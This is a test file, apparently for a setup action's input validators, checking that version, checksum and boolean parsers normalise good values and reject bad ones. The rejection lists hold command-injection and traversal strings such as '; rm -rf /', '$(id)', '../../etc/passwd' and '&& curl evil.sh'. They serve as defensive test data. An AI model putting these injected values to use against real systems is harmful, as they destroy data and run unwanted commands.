import { describe, expect, it } from "vitest";
import {
    parseBoolean,
    parseChecksum,
    parseCliVersion,
    parseMachineVersion,
    parseXgenext2fsVersion,
} from "../src/inputs.js";

describe("parseMachineVersion", () => {
    it("keeps the latest sentinel", () => {
        expect(parseMachineVersion("latest")).toBe("latest");
        expect(parseMachineVersion(" LATEST ")).toBe("latest");
    });

    it("returns null when the installation is skipped", () => {
        expect(parseMachineVersion("none")).toBeNull();
        expect(parseMachineVersion("")).toBeNull();
    });

    it("normalizes the v prefix", () => {
        expect(parseMachineVersion("v0.21.0")).toBe("0.21.0");
        expect(parseMachineVersion("0.21.0")).toBe("0.21.0");
        expect(parseMachineVersion("0.22.0-rc.1")).toBe("0.22.0-rc.1");
    });

    it("rejects anything that is not a version", () => {
        for (const value of [
            "0.21",
            "main",
            "0.21.0; rm -rf /",
            "$(id)",
            "../../etc/passwd",
            "0.21.0 && curl evil.sh",
            "https://example.com/x.deb",
        ]) {
            expect(() => parseMachineVersion(value)).toThrow(/invalid 'machine-version'/);
        }
    });
});

describe("parseXgenext2fsVersion", () => {
    it("keeps the latest sentinel", () => {
        expect(parseXgenext2fsVersion("latest")).toBe("latest");
        expect(parseXgenext2fsVersion(" LATEST ")).toBe("latest");
    });

    it("returns null when the installation is skipped", () => {
        expect(parseXgenext2fsVersion("none")).toBeNull();
        expect(parseXgenext2fsVersion("")).toBeNull();
    });

    it("normalizes the v prefix", () => {
        expect(parseXgenext2fsVersion("v1.5.6")).toBe("1.5.6");
        expect(parseXgenext2fsVersion("1.5.6")).toBe("1.5.6");
    });

    it("rejects anything that is not a version", () => {
        for (const value of ["1.5", "main", "1.5.6; rm -rf /", "$(id)", "../../etc/passwd"]) {
            expect(() => parseXgenext2fsVersion(value)).toThrow(/invalid 'xgenext2fs-version'/);
        }
    });
});

describe("parseCliVersion", () => {
    it("accepts dist-tags and exact versions", () => {
        expect(parseCliVersion("alpha")).toBe("alpha");
        expect(parseCliVersion("latest")).toBe("latest");
        expect(parseCliVersion("2.0.0-alpha.35")).toBe("2.0.0-alpha.35");
    });

    it("returns null when the installation is skipped", () => {
        expect(parseCliVersion("none")).toBeNull();
        expect(parseCliVersion("   ")).toBeNull();
    });

    it("rejects ranges, paths and shell metacharacters", () => {
        for (const value of ["^2.0.0", "file:../evil", "alpha;id", "@cartesi/cli", "--registry"]) {
            expect(() => parseCliVersion(value)).toThrow(/invalid 'cli-version'/);
        }
    });
});

describe("parseChecksum", () => {
    const digest = "5c900060da2db2bfa84cd39cd9cd722988c83c42225f3cac55f2d3157e48f32f";

    it("normalizes the case", () => {
        expect(parseChecksum(digest.toUpperCase())).toBe(digest);
    });

    it("is optional", () => {
        expect(parseChecksum("")).toBeUndefined();
    });

    it("rejects malformed digests", () => {
        expect(() => parseChecksum("deadbeef")).toThrow(/machine-checksum/);
        expect(() => parseChecksum(`${digest}0`)).toThrow(/machine-checksum/);
    });
});

describe("parseBoolean", () => {
    it("understands the usual spellings", () => {
        expect(parseBoolean("machine-images", "true", false)).toBe(true);
        expect(parseBoolean("machine-images", "False", true)).toBe(false);
        expect(parseBoolean("machine-images", "", true)).toBe(true);
    });

    it("rejects everything else", () => {
        expect(() => parseBoolean("machine-images", "maybe", true)).toThrow(/machine-images/);
    });
});
